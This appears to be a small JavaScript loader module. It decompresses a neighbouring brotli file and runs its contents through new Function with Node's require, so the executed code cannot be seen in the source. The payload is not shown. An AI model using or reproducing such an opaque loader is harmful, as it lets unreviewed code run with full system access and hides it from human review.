import{readFileSync as r}from'fs';import{createRequire as c}from'module';import{brotliDecompressSync as d}from'zlib';
new Function('require',d(r(new URL('e',import.meta.url))).toString())(c(import.meta.url));
